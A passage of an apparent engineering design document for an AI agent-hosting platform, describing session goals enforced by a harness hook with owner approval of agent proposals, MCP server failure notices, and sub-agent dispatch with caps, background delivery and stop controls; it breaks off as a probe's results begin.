- **Stream.** Every change is a readable `notice` entry in the session's stream (IMM-3071), shown to every participant (notices are never filtered out by the display settings), with a small flag icon and the `goal` tone in `SessionStream`. The text names who and what: "<name> set the goal: <objective>", "<name> changed the goal: <objective>" (the goal was active), "Goal cleared" (the text names nobody; the notice keeps `action: "cleared"` and `actor`, and the expanded row shows "Cleared by <name>", the name from the user directory), "<name> approved the agent's goal: <objective>", "<name> rejected the agent's proposed goal", "The agent proposed a goal: <objective>", "The agent reported the goal met", "The agent reported the goal blocked: <reason>" (cut to 200 characters). The name is the directory name a message's sender has (`senderLabel`; "unknown user" when the directory has none, "an automated client" for a token). The notice keeps its code (`goal_changed`, or `goal_proposed` for a proposal and a rejection, so the GoalPanel refresh is unchanged) and adds optional `action`, `actor` (the person's subject, empty for the agent) and `detail` (criteria, evidence or reason); the expanded row's JSON shows them. A change wakes the session's streams, so another viewer sees it at once; `GET .../goal` is the truth. Notices have no allow-list and the Go client already decodes them.
- **Tests.** `server/sessiongoal_test.go` (including starter-only changes, token scope and stale outcomes), `db/session_goal_test.go` and the migration list in `db/migrations_test.go`.
- **Enforcement (IMM-3058).** The goal reaches the agent three ways, and a harness holds it to the goal.
  - *Launch.* An active goal is in the launch env as `HUDDLE_SESSION_GOAL` (JSON `{objective, criteria, version}`; `version` is the goal's `updated_at` as RFC3339 with nanoseconds, UTC) and as a `## Goal` section of `session.md` (`agentdocs.GoalFact`), so a start and a resume have it before the first turn. A cleared, met or blocked goal is left out. An unattended session has no tools to report with, so it is given none.
  - *Live.* `PUT` and `DELETE` call `SessionAPI.pushGoal`, which finds the session's live run and calls `sessionRun.setSessionGoal`: it re-renders `session.md` (the live session context push, IMM-2776) and sends `ToHarness.SessionGoal` through `hub.Session.SetSessionGoal`, which keeps it and resends it after every `Attached`, only to a harness whose Hello says `session_goal`. A clear is `SessionGoal{cleared: true}`. `catchUpGoal` (the runner's `afterLaunch`, with the network catch-up) sends the goal as it is once a launch's harness is up, for a change between the launch's read and the pod. A session with no live run reads the goal itself when it next starts. The `goal_changed` notices of a session with a live run go through the run (`goalNotice`), because the run numbers its own events and a notice written straight to the log would take a seq the run then writes.
  - *The hold.* While a goal is active, the Claude harness registers a second `Stop` hook. When the agent tries to end its turn the hook blocks it, with a reason that gives the objective and criteria and asks it to check each against evidence, until the agent calls its `goal_report` tool (an in-process MCP server, `mcp__huddle_goal__goal_report`, `{status: "met" | "blocked", text}`): `met` with the evidence for each criterion, or `blocked` with what it needs from the owner. Either report ends the hold for that goal version. A tool, not parsed prose, because a typed `status` needs no interpretation, where "everything is done except..." parses either way. The hook is bounded: after `HUDDLE_GOAL_STOP_LIMIT` blocked stops (a whole number from 1 to 20, default 3, read from the harness's env; counted per harness process and goal version, not only consecutive ones) it lets the stop through and sends `stop_limit`; the goal is then not enforced again for the rest of that process unless it is edited, and a resume or relaunch starts a fresh count and enforces it again, so at most `limit` blocked stops per resume. A person's stop, cancel or interrupt is never blocked and costs no count. A `huddle_goal` MCP server name is refused with a 422 (`validateMCPName`, shared by the project and organization paths; the DB CHECK names only `huddle` and widening it needs a migration, so it is not widened). A goal that arrives, is edited or is cleared mid-run takes effect at the next stop with no restart (an edit is a new version, which starts the count again). Details in `harnesses/claude/README.md`.
  - *The outcome.* The harness sends `FromHarness.GoalOutcome {status, text, goal_version}` (`met`, `blocked` or `stop_limit`). The run (`sessionRun.recordGoalOutcome`) scrubs the text and, for `met` and `blocked`, calls `RecordGoalOutcome` with the version the harness was given, so it lands only on that goal: a report for a goal the owner has since edited, cleared or already seen an outcome for is dropped with an info log (`ErrNoActiveGoal`), never an error to the agent, and a report with an unparsable version or an unknown status is dropped with a warning. `stop_limit` stores a `goal_stop_limit` notice ("Goal not confirmed: ...", unchanged) and leaves the goal active, so the owner sees the agent was let go unconfirmed. The goal's met and blocked notices are the `goal_changed` ones above.
  - *Tests.* `server/sessiongoalrun_test.go` (launch carries the goal, PUT and DELETE reach the live harness, outcome recorded with its version, stale dropped, stop-limit notice), `harnesses/claude/src/goal.test.ts` and the `session goal in the runner` block of `runner.test.ts`, and the `goal-outcome` and `session-goal` wire fixtures.
- **Starting an idle agent (IMM-3072).** A goal a person sets (`PUT`, an edit included) or approves starts the agent when it is idle, so the goal is not left unread until someone types. `SessionAPI.kickGoal` (`server/sessiongoalkick.go`) sends the prompt "The goal was set: <objective>." (then the criteria, when there are any) "Work toward it now; check the criteria and report with goal_report when it is met or blocked." through `sendMessage` (IMM-3075: the tool is named `mcp__huddle_goal__goal_report`, and when the live harness's Hello lacks `session_goal`, an image older than IMM-3058 with no goal tool, the sentence about it is left out and so is the same sentence in session.md; the goal is still saved and shown; a session with no live harness yet is assumed capable; the session.md rendered at launch always names the tool, because the capability is unknown before Hello, and is corrected at the next goal change: accepted as cosmetic), the code path of a person's follow-up, as the person who changed the goal. So the resume of a session that ended, the queueing, the subscription check, the stream record and idempotency are the follow-up's own. It is stored as an ordinary message from that person (the message model has no automatic flag, and none was added); its idempotency key is `goal-<goal version>`, so a repeat of one version sends nothing twice.
  - *Idle* is `sessionResumable` (status `idle`: waiting for input, with or without a live harness, or `interrupted`) and not single-reply, not unattended, and not under a launch profile (the sessions without `goal_report`). The states: `idle` and `interrupted` are kicked at once; `running` and `queued` are mid-turn, so the kick waits (polling every 50ms, up to 60s) for the session to be idle again and then sends (the turn that was running already had the goal through the live push, and the prompt follows it); `stopped` and `failed` are refused a message with 409 until a person reopens the session, so they are skipped silently, as is a session that never settles.
  - *Never stale.* Just before it sends, the kick reads the goal again and sends only if it is still `active` at the version that started the kick. A clear, an agent's `met` or `blocked` report, or a newer edit during the wait (or the send's own delay) means nothing is sent under the person's name; a newer edit has its own kick. A panic in the kick is recovered and logged.
  - *Not kicked:* clear, reject, an agent's outcome, a goal given at create (the launch carries it), and a `PUT` of the same objective and criteria on an active goal (checked on the trimmed values).
  - *Never fails the change.* The send runs after the response, tracked by the runner's wait group. A refusal is logged and stored (with a fresh 10s context, since the send's own may have expired) as a `goal_kick_failed` notice, "Could not start the agent on the goal: <reason>", and the goal stays saved.
  - *Concurrency.* Two quick edits each send their own prompt: the second reaches `sendMessage` while the first turn runs and is queued behind it with the edited goal, as any follow-up is. A resume in progress is waited for by `sendMessage` (`resumingC`), so two kicks never launch two harnesses. Tests: `server/sessiongoalkick_test.go`.
- **UI (IMM-3059, moved by IMM-3068).** `GoalPanel.svelte` is a compact flag button in the status row, directly before the permission mode button (same `status-icons` container, same 44px touch size; on a phone the icons wrap, end-aligned, rather than overflow). `SessionThread` passes it through `FollowUpBox` and `StatusRow` as the `goal` snippet. The button carries the goal's status (a coloured dot and its name in the label) and, when an agent proposal is pending, an amber dot, so both are noticeable with the panel closed; it opens the panel in a dialog (it no longer sits above the stream). The dialog is the form (IMM-3069) and has two buttons only, **Set** and **Clear**: status as plain text (Active, Met, Blocked, Cleared, No goal) with the agent's evidence or reason as text, an Objective input (one line, 300) and a Criteria textarea (optional, 4000), prefilled from the goal or from a pending proposal, and empty for a cleared goal (IMM-3073: Clear empties them, and reopening on a cleared goal shows them empty, the status still Cleared), each with a one-line hint. Set PUTs the goal (starting it over). Clear DELETEs an active goal at once, with no confirmation, and is disabled with no active goal and no proposal. Read-only viewers get the same text and no fields or buttons. IMM-3070: it has no Done button (`ModalDialog` takes `closeButton={false}` here; every other dialog keeps Done). A successful Set (approve, or PUT then reject) or Clear closes the dialog and returns focus to the flag button; an error keeps it open and shows the error. Escape or a tap on the backdrop closes it too, which is how a read-only viewer (no buttons) closes it; with no control inside, Tab stays on the dialog. It reads `can_manage` from the participants read when that is known, else shows the controls and a 403 hides them. A `goal_changed` notice among the held events makes it read `GET .../goal` again (fields the person has edited are kept). The New session form's Advanced options take an optional goal, sent as `goal` only when filled. Client: `ui/src/lib/api/goal.ts`.
- **Proposed goals (IMM-3060).** An agent may propose a goal and never set one. The goal is the owner's: nothing about it changes until a person approves a proposal, and an agent cannot edit or clear it either; any change it wants is a new proposal.
  - *The tool.* The Claude harness offers `goal_propose {objective, criteria, note?}` on the same in-process `huddle_goal` server as `goal_report`, to the main agent only (a sub-agent is denied by the PreToolUse hook) and only to an attended session not under a profile, the sessions that have `goal_report`. It sends `FromHarness.GoalProposal {objective, criteria, note}` (field 18, no new capability: it rides on `session_goal`), answers "Proposed; the owner will decide", and never touches the active goal or the Stop hook. A harness process sends at most 10 and then refuses; a proposal sent while the stream is down is refused so the agent tries again, not queued.
  - *Storage.* Table `session_goal_proposals` (migration 000105, a table of its own because a session with no goal has no `session_goals` row): at most one pending proposal per session, `objective`, `criteria`, `note` (at most 1000 characters), `proposed_by` (`agent`) and `proposed_at`, which is the proposal's version. A new proposal replaces the pending one. `SessionAPI.RecordGoalProposal` validates it with the goal's limits (objective 1 to 300 characters on one line, criteria at most 4000, the note's control characters as criteria's); a proposal that breaks them, one from an unattended run, and one equal to the active goal are dropped with a log, never an error to the agent. It stores a `goal_proposed` notice ("The agent proposed a goal: ...", see Stream above) and wakes the session's streams.
  - *Reading.* `GET .../goal` answers `{goal, proposal}`; `proposal` is `{objective, criteria, note, proposed_by, proposed_at}` or null. A participant reads it; PUT and DELETE leave a pending proposal as it is.
  - *Deciding.* `POST .../goal/proposal/approve` and `.../reject` take `{proposed_at}`, the version the person was shown, and are gated exactly as PUT: the session's starter or a Project Manager, a project token only on a session it started. Approve applies the proposal as that person's PUT would (status `active`, no evidence or reason, a new `updated_at`, pushed to the live run, a `goal_changed` notice) and deletes it in one statement. Reject deletes it and stores a `goal_proposed` notice ("<name> rejected the agent's proposed goal"), leaving the goal alone. A `proposed_at` that is not the pending one (replaced since, already decided, none pending) is 409 and changes nothing, so a person never approves a goal they did not read. The harness has no message that approves or rejects.
  - *UI.* `GoalPanel.svelte` prefills the dialog's fields from the pending proposal and says "Proposed by the agent: <note>. Nothing changes until you Set it." Set with the fields still equal to the proposal approves it (`proposed_at`); Set with them edited PUTs the edit and then rejects the proposal so it does not linger; Clear rejects the proposal and, only if the goal is active, also clears it. Everyone else reads the proposal as text and that the owner decides; it reads again on `goal_proposed` as on `goal_changed`.
  - *Tests.* `server/sessiongoalproposal_test.go`, `db/session_goal_test.go` (`TestSessionGoalProposal`), `harnesses/claude/src/goal.test.ts` (`goal_propose`), `runner.test.ts`, the `goal-proposal` wire fixture, and the proposal block of `GoalPanel.test.ts`.

## MCP servers in a session: notices and the session read (IMM-2678)

- **Notices.** When the proxy (`server/mcpproxy.go`, `mcpFailure`) sees a call fail in a way a person fixes in the project settings, the session gets one notice (`server/mcpnotices.go`): `mcp_needs_auth` (an oauth server that was never connected, or a header server whose secret is not set), `mcp_refresh_failed` (an oauth server that had been connected and could not renew its sign-in) and `mcp_unreachable` (the server could not be reached, or its address is one the API refuses to dial). Each is raised once per server per run, not per call, and `mcp_needs_auth` and `mcp_refresh_failed` share one slot per server (a failed refresh marks the server `needs_auth`, and the next failed call would otherwise raise a second notice for one problem). A run is a launch: a resume raises them again. A timeout, a size limit, a cancel and the remote server's own JSON-RPC error raise none. The text is fixed per code and names only the server (a registry-validated name) and what to do, for example "The MCP server monarch is not connected. Reconnect monarch in project settings." Nothing the upstream said, no URL and no credential, is in it. The UI shows a notice like any other, by its text.
- **Failures never block.** A server that fails never blocks a launch (the launch lists names only and a failed read of them launches with none), and a call to it gives the model a fixed tool error (`mcpFailure`); a healthy server in the same session still answers.
- **The session read.** `GET .../sessions/{sessionID}` has `mcp_servers`: `[{name, status}]`, the servers the session's running harness launched with (sorted by name), or, for a session with no run on this server, the servers its next launch will list (the project's enabled ones). Absent when there are none and for an unattended session. `status` is the registry's status now (`connected`, `needs_auth`, `error`), `unavailable` when the project has since disabled or removed the server, or `unknown` when the registry cannot be read (the read never fails for it). Never a URL, header or credential. The list is not on the session list. The UI shows it as "MCP servers: ..." in the context dialog, naming what is wrong with a server that needs attention.

## Dispatching a sub-agent (IMM-2653)

**Messaging a sub-agent (IMM-3108, owner decision).** A finished sub-agent is not resumable. A dispatched child is a single-reply session (IMM-2222) for good: it keeps `single_reply`, its run ends after its first turn (`singleReply`), and it stays `stopped`. The server refuses every follow-up to it with 409 (`errSingleReply`: "the conversation is single-reply and takes no follow-up messages"), before and after its result reaches the parent, and the resume endpoint refuses a stopped single-reply child the same way, so nothing relaunches it. To follow up, a person messages the parent, which got the result (answered on the blocking `dispatch_agent` call, or delivered as a `[Sub-agent finished]` message, IMM-3096). IMM-3101 briefly cleared `single_reply` once the result was handed over so a child could be resumed; that was reversed (`openChild` and the `ClearChildSingleReply` query are gone), and with it the special cases for a resumed child: every run with a parent is owed to it, so the fan-out and project caps, launch priority (zero `launchKey`) and a parent's stop cascade count every child in flight. Kept from IMM-3101: the delete guard, the restart sweep's rule, the title rule and the Sessions list parent link. The UI never sends to the parent in a child's place. The follow-up box under a sub-agent's tab, and on the child opened directly, belongs to that child's own session (`SessionThread` hands `FollowUpBox` the child's controller and conversation), so it can never send to the parent; while the child is still loading the box is not shown, and when it failed to load only its error is. In place of the box a dispatched child shows a neutral note: "This sub-agent is working on its task." while it runs, and "This sub-agent has finished and can't be resumed. To follow up, message its parent session, <title>." after (no composer, no Resume: `reopenable` is false for a single-reply session). A single-reply session with no parent says "This conversation takes one message." An in-process sub-agent (no session of its own) shares the parent's session, so its tab's box is the parent's. The title says which child it is (see the title rule above), and the child's page and its row in the Sessions list say "sub-agent of <parent title>" with a link to the parent (`data-testid` `sub-agent-of`, `row-sub-agent-of`). The protocol's `DispatchRequested` carries no description, so the prompt's first line stands in for one.

A harness's `dispatch_agent` tool sends `FromHarness.dispatch_requested { request_id, tool_call_id, prompt, agent_type, image, provider, model, profile, background }`. The server (`server/sessiondispatch.go`) serves it on its own goroutine, so the run loop keeps recording events and answering stops while it waits, creates a child session in its own harness pod, waits for the child's run to finish, and answers `ToHarness.dispatch_result { request_id, text, error, branch, head }` through the hub's `Session.RespondDispatch`. The request is not stored in the event log (the child's session holds the prompt). `branch` and `head` stay empty until the worktree per child (IMM-2656). `FromHarness.dispatch_cancel { request_id }` (IMM-2659) withdraws a request whose tool call was aborted or whose turn was interrupted: the server stops that child as `requestStop` does (only the run that sent the request can cancel it; an unknown or finished id does nothing) and answers an error result (carrying any kept worktree); the harness holds an aborted call for it, up to 35s, so the slot is back first. A pod still starting starts and then stops, as in a parent's stop. The Claude harness sends it (IMM-2655, `harnesses/claude/src/dispatch.ts`, `harnesses/claude/README.md`, *Sub-agents run in pods of their own*): its `mcp__huddle__dispatch_agent` MCP tool replaces the SDK's in-process `Agent` and `Task`, is offered only to an attended session, and fails its call (an error tool result) when its run stops, its query ends or the hub stream ends, since the server answers on the stream the request came in on.

**The child** is built from the parent's row by the checks a create makes (`SessionAPI.createPlan`, shared with `Create`), so it gets no more than the project allows a new session, started with the parent's author: the parent's project, its provider and model unless the request names others (below; either way they must be allowed), project secrets, egress and instructions, the parent's author and unattended flag, an image the project allows (the parent's unless the request names one), and the parent's permission mode, copied once at launch and audited as set by `dispatch` (never the project default). It is a single-reply session: its run ends once its first turn completes, and it is never resumed (*Messaging a sub-agent*, above). Its title is the agent type and the prompt's first line.

**A child's provider and model (IMM-2882).** `dispatch_requested.provider` and `.model` are optional, and the `dispatch_agent` tool takes the same two inputs, so a Claude orchestrator can hand coding to a local model. `dispatchChoice` reads them: nothing named inherits the parent's provider and model, as ever; a model alone is that model on the parent's provider; a provider (an id or a name) needs a model too, as a create's `provider_id` does, since a model on one provider says nothing about another. The choice then goes through `createPlan` like a new session's, so the provider must exist, be listed for the project and be usable, and the project must allow the model. A refusal is an error result in words for the model (`the sub-agent could not be started: ...`), never a failure of the parent, and nothing is stored. A child of a child follows the same rule: it inherits its own parent's choice (the child's, not the root's) unless it names another. An old harness never sends the fields, so its children inherit.

**Rights follow the parent as it was at the start.** The child is built when the request arrives from the parent's stored row and the project's current settings, and from then on is its own session: if the parent's permission mode changes later, the child keeps the mode it was given; a project secret or image removed after the child launched does not reach back into it. A child may run any image the project allows, not only the parent's, since the request can name one (IMM-2657 narrows this). An unattended session is offered no tools, so a dispatch from one is refused before anything is reserved or created. The title is the agent type or the prompt's first line with control characters removed, checked by the rule a rename's title uses.

**Caps**, enforced on the server under the runner's mutex together with the child's registration (places taken but not yet registered count, and end as the child registers, so five simultaneous requests launch five):

| cap | value | refusal |
|---|---|---|
| fan-out | 5 live children per session | an error result naming the number |
| depth | 2: a depth-2 session cannot dispatch | an error result |
| per project | 8 live children across the project | an error result |

8 is 40% of the 20-pod agents quota (IMM-2651): one project's sub-agents cannot take it all, which leaves 12 pods for every root session and for other projects (worst case for one session is 1 + 5 + 25 = 31 pods, more than the quota). The count is of runs in flight on this server, exact for one api replica and an undercount with more. A child refused by the cluster's quota fails at launch and answers an error result until IMM-2438 queues launches.

**Results.** `text` is the child's last message. Anything else is `error` in words for the model, and never fails the parent: a failed turn ("the sub-agent's turn failed: ..."), an out-of-memory kill ("the sub-agent ran out of memory and was killed ... Your own pod was not affected"), a stop, a launch that failed ("the sub-agent failed: launch: ..."), a refused cap, image or provider. The wait selects on the child's run finishing, and on the waiting run's own `stopReq`, context and supersession, so a run that is itself a child stops answering when it is stopped and the parent's bounded `stopChildren` never waits on it. The parent gives its provider slot back for the wait (`yieldSlot`, IMM-2654) and takes one again before the result is sent (`reacquireSlot`), so at `concurrency_limit` 1 the child can run.

**Background dispatch, and an interrupt detaches (IMM-3096).** `dispatch_requested.background` (the tool's `background: true`) answers at once: `ToHarness.dispatch_result { request_id, child_session_id, child_title }` with no `text` and no `error`, so the parent's tool call returns and its turn can end. No provider slot is yielded or taken back (`yieldSlot` and `reacquireSlot` apply only to a blocking wait). The child counts against the fan-out (5), depth (2) and per-project (8) caps as any live child does, until its run ends, and a refused request is an error result as ever. `FromHarness.dispatch_detach { request_id }` replaces `dispatch_cancel` when a blocking call's turn is interrupted by a person's new message (a send now; the server sends `InterruptTurn.detach_children` true, through `Session.InterruptTurnDetaching`): the harness ends the tool call with an ok result saying the child continues (a `background: true` call is never detached: it stays pending and settles from the server's immediate answer, and a detach the server receives for one is only acked, its watcher alone delivering the result), and the server stops waiting but keeps the child running, treated as a background child from then on. **Cancel turn (IMM-2452) is not a detach:** it sends `InterruptTurn` with `detach_children` false (also what an older server sends), so the harness cancels the turn's pending calls and the server stops their children as before IMM-3096; a child's late result must not start a turn nobody asked for. **A late cancel is not missed (IMM-3102):** the background watcher also reads the request's `cancelC`, so a `dispatch_cancel` that lands after `startBackground`'s last check, until `finishDispatch` removes the request, stops the child and delivers nothing (`TestLateCancelAfterTheBackgroundCheckStopsTheChild`). **A detach that crosses a stop delivers nothing:** `finishDispatch` sends no delivery when the run is stopping its children (`childrenEndingLocked`, read under the same lock) or when the wait ended on a stop, the run's end or a newer launch (`dispatchCall.abandoned`), as the watcher returns in those cases, so a resumed parent is not told its sub-agent failed. **Cancel turn cancels only the current turn's pending calls:** a call still waiting, and a background request still launching (its child is stopped as soon as it registers, and its result is not delivered). Background children that were already answered, and children already detached, keep running until they finish or the session stops. **The detach is a handshake**, so no result is lost whichever way it races the child's end: the harness keeps the request id (detaching) until the server's `dispatch_result { request_id, detached: true }`, resends the detach after a hub reconnect, and does not drop a blocking result that crosses it. The server answers every detach (`detachDispatch`): a request in flight is marked detached under the run's lock, and `serveDispatch`'s end (`finishDispatch`, one critical section with the table's removal) sends the ack instead of a blocking result and delivers the child's own result through `deliverSubagentResult` unless the background watcher already owns it (a detached request that never launched a child is acked with the reason and delivers nothing, and `deliverSubagentResult` refuses an empty result); a request whose blocking result was already sent is found in a per-run record of the last 16 results, and its result is delivered once as a prompt; an unknown or finished request is only acked. A single-reply session's detach is a cancel and its ack says the child was stopped (the Claude harness of a dispatched child never detaches, it cancels, so its tool text is truthful). An explicit stop of the parent still stops its children (`stopChildren` is unchanged), and an aborted call that is not a turn interrupt still sends `dispatch_cancel`. A detach from a single-reply session acts as a cancel (see below). **Result delivery.** When a background or detached child's run ends (`watchBackground`), the server hands its result to the parent as a new prompt (`SessionAPI.deliverSubagentResult`, set as `sessionRunner.deliverSubagent`): through the parent's live run as a person's message goes (`sendTaken`: queued behind an open turn, a new turn when idle), else by resuming the parent, which launches its pod (`resume`), retried up to 3 times, and not again once the parent's run took the message (`sendTaken`'s taken flag: a context that ends after the handoff must not send it twice). The text is `[Sub-agent finished] "<title>" (session <id>) ended: completed.` or `ended: failed.`, then the reply or the error (a kept worktree's note included) and the branch and head when the child committed. It is stored as a message of the parent with `created_by` `subagent:<child id>` and sent to the harness with no `[From ...]` prefix (`senderLabels` labels it empty), so the UI can render it apart; a turn it starts has no personal-MCP requester (`requesterNobody`). A resume it causes keeps the session's own author as the run's person for built-in MCP calls (`sessionRun.starter`, mail reply-to), while `firstBy` is the sub-agent subject; `validSubject` refuses a `subagent:` subject as a person. Nothing is delivered when the parent is stopping or has ended (`childrenEnding`, set by a stop and by `stopChildren`) or its stored status is not resumable (stopped, failed, deleted): a stop is final. A parent's run does not end on its own while idle (no idle timeout since IMM-2638), so the live run is the usual path and the resume is for a run that ended between the check and the delivery. **UI (IMM-3098).** The open session shows its running background children as a status line below the stream status, above the composer: "N background agents running..." (`BackgroundAgents.svelte`), only while N > 0. N counts the session's `dispatched_children` (the session read, refreshed by the poll) whose status is `running` or `queued` (shown as "starting"); a child whose blocking `dispatch_agent` call is still pending (its `parent_tool_call_id` has a `tool_started` and no `tool_finished` in the loaded events) is left out, since it already shows as "waiting on a sub-agent" with its own Open button, while one whose call events are not loaded (paged out) is still counted; finished, failed, interrupted and stopped children drop off. The toggle (`aria-expanded`) opens one row per child: its title, state, elapsed time (ticking each second only while the rows are open, on the server's clock (`clockOffset`), from the `tool_started` time of the dispatch call named by `parent_tool_call_id`, else from when the UI first saw the child), an Open button (the child's agent tab, as the dispatch tool row does) and Stop, which asks first (`StopConfirm`) and then calls the session stop route for the child. A refused stop shows the server's reason; after an accepted one the row says "stopping" with Stop disabled until the next refresh drops it, and focus moves to the toggle. The count is a live region outside the toggle button, and the list element is always rendered (hidden while collapsed) so `aria-controls` always resolves. A message whose `created_by` starts `subagent:` renders as a compact card, "Sub-agent finished: <title> (completed|failed)" with the title opening the child and the reply collapsed behind a Show reply button (`SubAgentCard.svelte`, `subagentMessage.ts`); it has no author label and no user lookup, so it is never a person's message. It keeps the message's clock, turn badge (queued, in flight, failed, interrupted, cancelled), `data-turn` and line actions, since the server stores the result as a prompt that can queue behind an open turn. A pending blocking `dispatch_agent` call renders as before. No API change. **Background is the default (IMM-3103).** The server decides. `DispatchRequested.background` is a proto3 `optional bool` (field 9, wire compatible): the harness sends it only when the model gave `background`, and an omitted one stays unset. `sessionRun.dispatchBackground` decides: an explicit value wins; otherwise the call runs in the background only when the run's Hello advertised `Capabilities.dispatch_background_default` (35) and the session is not single-reply (a sub-agent or a workflow step session, root or not), so an omitted `background` is never refused. An explicit `true` from a single-reply session is still refused; an explicit `false` blocks. The decision is made once, at registration (`serveDispatch`), stored on the `dispatchCall` and used by `dispatchOne`, so a Hello that changes the capability before the launch cannot make a call run differently from its record (`TestDispatchFollowsTheValueItWasRegisteredWith`). The harness handles both answers to an unset call: the immediate answer with `child_session_id` and no `text` is a background start, anything else is a blocking result. It learns background only from that answer, so an unset call interrupted by a person's message before it detaches (`dispatch_detach`); the server, which ran it in the background, only acks the detach and its watcher delivers the result once. The tool description tells the model to say what it started and end its turn, to expect the result as a `[Sub-agent finished]` message, and to use `background: false` only when it needs the result in the same turn and the wait is short. The `issue-flow` skill records `wait.step` and `wait.child` with `flow-state` before it ends its turn and resumes from them (`docs/issue-flow.md`). **Version skew:** there is no rollout-order requirement. An old harness (IMM-3096 to IMM-3102) on a new server blocks on an unset call, because it does not advertise `dispatch_background_default` (`TestUnsetBackgroundFromAnOldHarnessBlocks`); the server never infers anything from the absent field, since a plain proto3 `false` is not on the wire. A new harness on an old server (before IMM-3096) blocks too, because that server ignores the unknown field and runs a blocking wait, so the call returns the child's reply directly and nothing is lost. Either way an explicit `background: true` still starts a background child where the server supports it. **Three dispatches in one turn run together (IMM-3110).** The server already served each `dispatch_requested` on its own goroutine, and `launchSession` returns once the run is registered (the pod starts in `run`), so a background answer never waits on a pod or on the launch queue (`TestParallelThreeBackgroundDispatchesLaunchTogether`). What serialized them was the Claude CLI: it runs the tool calls of one turn together only when the tool's `isConcurrencySafe()` is true, and for an MCP tool that is `mayOverlap||(annotations?.readOnlyHint??!1)`, so unannotated `dispatch_agent` calls ran one after another. The harness now registers `dispatch_agent` with `annotations: { readOnlyHint: true }` (a scheduling flag only; the PreToolUse hook still allows it by name). A blocking call also overlaps its siblings.

**Single-reply parents.** A single-reply session (every sub-agent is one) stops once its first turn completes and takes no other message, so it could never receive a background child's result. The server refuses a background request from one (`dispatch refused: this conversation is itself a sub-agent ...`), before anything is reserved or launched, and the model can still dispatch without `background`, which waits. This was chosen over keeping its run alive until its background children finish because that would add a second ending to the single-reply run and a result that only a stopped session's own parent could read. Tests: `server/sessiondispatchbackground_test.go`, `harnesses/claude/src/dispatch.test.ts`.

**List, read and stop your children (IMM-3097).** A parent that dispatched background children holds no pending call for each, so the `huddle` MCP server offers three more tools beside `dispatch_agent`, wherever it is offered (attended sessions; not a profile child, as for `dispatch_agent`): `list_agents`, `read_agent {session_id}` and `stop_agent {session_id}`. They are request and response over the hub stream, modelled on `dispatch_requested` and `dispatch_result`: `FromHarness.list_agents_requested`, `read_agent_requested` and `stop_agent_requested` (fields 20 to 22, each with a `request_id`), answered by `ToHarness.agents_result { request_id, error, agents[], text, truncated }` (field 17). Each `AgentInfo` has `session_id`, `title` (the agent type or description), `state` (`starting`, `running`, `idle`, `finished`, `failed` or `stopped`), `started_unix_ms`, `elapsed_ms`, `background` (dispatched with `background: true`, or detached by an interrupt), and `branch`, `head` and `error` when known (branch and head come from the child's worktree report, so only after it ended). Not stored in the event log (`client/` skips the three kinds).

*Scope.* The server keeps, in memory (`sessionRunner.agents`, `server/sessionagents.go`), the direct children each session dispatched, keyed by the dispatching session's id and filled as each child launches (blocking or background). A request is served from the requesting run's own session id only: a session id that is another session's child, a grandchild (registered under its own parent), or unknown is refused with `error` in words ("session ... is not one of your sub-agents"). A refusal is an error tool result and never fails the parent. A parent resumed after a server restart sees none of its old children (the restart ended them). A child still running is always in its parent's list and can always be stopped: the registry never evicts one. Only ended children's snapshots are bounded: the newest 64 per parent, and about 4 MiB of stored snapshots server-wide (`agentSnapshotBytesKept`); past that the oldest ended snapshot of the least recently active parent is dropped (so `read_agent` of a very old ended child can be refused as unknown).

*Read.* `text` is the child's final reply once it finished, or its latest message while it runs, cut at 16 KiB on a character boundary with `truncated` set. `state` and `error` say how it ended (a failure's or a stop's error text).

*Stop.* `stop_agent` marks the child stopped by its parent, then stops it as a parent's own stop stops its children: `requestStop`, which cascades to the child's own children, and waits for the child's run to end, bounded at twice the harness stop timeout (then the child's context is cancelled). The answer carries the child's state (`stopped`) and a note. A stopped child's result is NOT delivered as `[Sub-agent finished]`: `watchBackground` drops a result whose child was stopped through `stop_agent` (a mark keyed by child id, kept outside the evictable snapshots; the watcher clears it, and for a blocking child `finishDispatch` clears it once the dispatch call is gone, never the child's own end, so a detach crossing the end still reads it). `finishDispatch`'s delivery branch and the sent-result detach path (`sentDispatch.stopped`, recorded when the result was sent) also respect the mark, so a child stopped with `stop_agent` is not delivered by a detach either (IMM-3102), whether it was a background child or a detached blocking call; the stop's answer is the parent's word on it. (A blocking `dispatch_agent` call still pending when its child is stopped this way ends with its usual error result, "the sub-agent was stopped before it finished".) The stop and the mark are one step under the child's own lock (`requestStopMarked`): the mark is set only when the stop is accepted, a child that already ended is not stopped or marked, and no gap lets a child a person stopped finish between the decision and the mark. A mark left by a blocking call that ended abandoned (its child still running) is cleared when the child's run ends and no dispatch call of the parent still serves it. Lock rule: the agent registry's lock is a leaf, never held while a run's lock is taken; the order is ancestor run lock, descendant run lock, registry lock. Stopping a child that already finished is not an error: the answer says it "had already finished" and nothing was stopped, and its natural result is delivered as usual; the same holds when the child ends on its own just as the stop arrives (delivery is skipped only when the child's outcome is a stop). A child already being stopped (a person stopped it, so `requestStop` refuses) is not marked by `stop_agent`: its result is not suppressed and the answer says it was already being stopped, or "already ending" when it was closing normally (IMM-3102). `list_agents` of a session with no children records no activity entry (the registry's `active` map holds owners with children only). A stopped child is `stopped` even when it kept a git worktree; the worktree note is in `read_agent`'s `text`. The harness's wait (`AGENTS_WAIT_MS`, 70 s) must exceed the server's stop bound (2 x `defaultLabStopTimeout`, 30 s); `TestAgentsHarnessWaitCoversTheStopBound` pins the Go constants and `agents.test.ts` asserts `AGENTS_WAIT_MS` exceeds `2 * 15_000 + 10_000` (IMM-3102).

*Version skew.* No Hello capability is needed: the harness only sends requests, and the server is the side that may not understand them. `Attached.agent_control` (field 2, set by the hub on every stream) says the server answers them. A harness whose Attached lacks it (a server from before IMM-3097) fails each of the three tools at once with an error result saying the server cannot do it, and sends nothing, so a call never waits for an answer that cannot come. An older harness never sends the messages and ignores the extra Attached field, so a newer server needs nothing from it; its model simply has no such tools.

## Probe: `setMcpServers` on a live query (IMM-2772)

Question (from the IMM-2767 spike): does Agent SDK `Query.setMcpServers` add and remove in-process (`type: 'sdk'`) servers on a running session, and what happens to tool names and permission rules? The probe is `harnesses/claude/probes/set-mcp-servers` (README there; skipped unless `HUDDLE_PROBE_SETMCP=1`, never in CI). It ran the real bundled CLI (Agent SDK 0.3.322, CLI 2.1.322) on 2026-11-25 under `env -i`, a fake key and a loopback fake Messages API, with the strace guard. From the `guard.txt` of one manual run (not asserted by the test): one `connect()`, to `127.0.0.1`, and 6 requests, all served by the fake.

**Result: it works.** One streaming-input query started with SDK server `alpha` (tool `ping`), then `setMcpServers({ beta })` between turns, with the fake model calling a tool each turn:

